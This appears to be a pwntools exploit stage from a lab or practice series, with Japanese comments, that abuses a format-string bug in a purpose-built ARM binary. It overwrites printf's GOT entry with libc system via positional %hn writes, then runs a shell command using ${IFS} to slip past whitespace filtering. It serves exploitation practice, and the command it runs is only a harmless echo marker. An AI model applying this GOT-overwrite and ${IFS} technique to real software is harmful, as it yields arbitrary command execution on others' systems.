"""部分 RELRO の GOT を書き換えて printf を system にする（Lv15）。

題材は `hello_armhf_fmt_lazy`（`printf(buf)`、**部分 RELRO** / canary 無し / No PIE / NX）。
`printf@got` が書き込み可能なので、書式文字列の `%hn` で GOT を書き換えられる。

- `printf@got` は固定アドレス（No PIE なので `0x30010`）。4バイトを上位・下位の
  2回に分けて `%hn` で書く
- 書き込み先のアドレスは、書式文字列の後ろ（buf+96）に置く。`scanf("%s")` で読むので
  アドレスのバイト列に空白が無いことを確認する（`0x30010` / `0x30012` はどちらも無い）
- **最初の `%hn` は素で書くと 0 が入る**（その時点で出力 0 文字のため）。0x4089 を書くには
  先に 0x4089 文字を出しておく必要がある。位置指定の幅を使う `%29$16521c` で確保する
  （`%16521c` のような非位置指定を先に置くと glibc が `invalid %N$ use` で abort する）
- 書き換えた後、次の入力を `system` に渡す。`echo${IFS}PWNED_ARMHF_LV15` は空白を含まないので
  `scanf("%s")` で切れず、しかもシェルでは `echo PWNED_ARMHF_LV15` に展開される
"""
from .common import *

from . import marker as stage_marker

MARKER = stage_marker(15).encode()
ADDR_OFF = 96      # 書式文字列の後ろに置くアドレス配列の位置（buf 先頭から）
IDX_LO = 28        # buf+96 は %28$p に当たる（実測）
IDX_HI = 29        # buf+100 は %29$p


def build_payload(system_addr: int, got: int) -> bytes:
    """system_addr を GOT（got と got+2）に書く書式文字列を組む。"""
    halves = sorted([(system_addr & 0xFFFF, IDX_LO), ((system_addr >> 16) & 0xFFFF, IDX_HI)])
    written = 0
    spec = b""
    for value, idx in halves:
        delta = (value - written) % 0x10000
        if not spec:
            # 最初の1回は幅を位置指定で確保してから書く（素の %N$hn は 0 を書く）
            spec += b"%%%d$%dc%%%d$hn" % (idx, value, idx)
        else:
            if delta:
                spec += b"%%%dc" % delta
            spec += b"%%%d$hn" % idx
        written = value
    addrs = p32(got) + p32(got + 2)      # IDX_LO → got, IDX_HI → got+2
    return spec + b"A" * (ADDR_OFF - len(spec)) + addrs


def run() -> bool:
    from pwn import ELF

    elf = ELF(binary("hello_armhf_fmt_lazy"), checksec=False)
    got = elf.got["printf"]
    libc = libc_elf()
    system_off = libc.symbols["system"]

    io = spawn("hello_armhf_fmt_lazy")
    base = libc_base(io.pid)
    if base is None:
        log.failure("libc のベースが maps から取れない")
        io.close()
        return False
    system = base + system_off
    log.info(f"libc base={base:#x} system={system:#x} printf@got={got:#x}")

    if not all(clean_addr(a) for a in (system, got, got + 2)):
        log.failure("アドレスに scanf が切るバイトが入っている")
        io.close()
        return False

    payload = build_payload(system, got)
    if not clean_addr(int.from_bytes(payload[ADDR_OFF:ADDR_OFF + 4], "little")):
        log.failure("ペイロード後半のアドレスが空白を含む")
        io.close()
        return False

    io.sendline(payload)
    time.sleep(0.4)
    try:
        # 出力形と入力形を分ける: shell は ${IFS} を空白に展開するので、
        # 成功時の出力は「MARKER OK」、失敗時の echo は「echo${IFS}MARKER${IFS}OK」。
        io.sendline(b"echo${IFS}" + MARKER + b"${IFS}OK")
        time.sleep(0.5)
        out = io.recvrepeat(1.0)
    except EOFError:
        out = b""
    io.close()

    # 失敗時は printf(buf) が "echo${IFS}PWNED_...${IFS}OK" をそのまま出す。
    # 展開後の形（マーカー + 空白 + OK）だけを成功とみなす。
    if MARKER + b" OK" not in out:
        log.failure(f"GOT 書き換えが効いていない: {out[-120:]!r}")
        return False
    log.info("printf@got を system にしたら、次の入力がシェルで実行された")
    print(MARKER.decode())
    return True
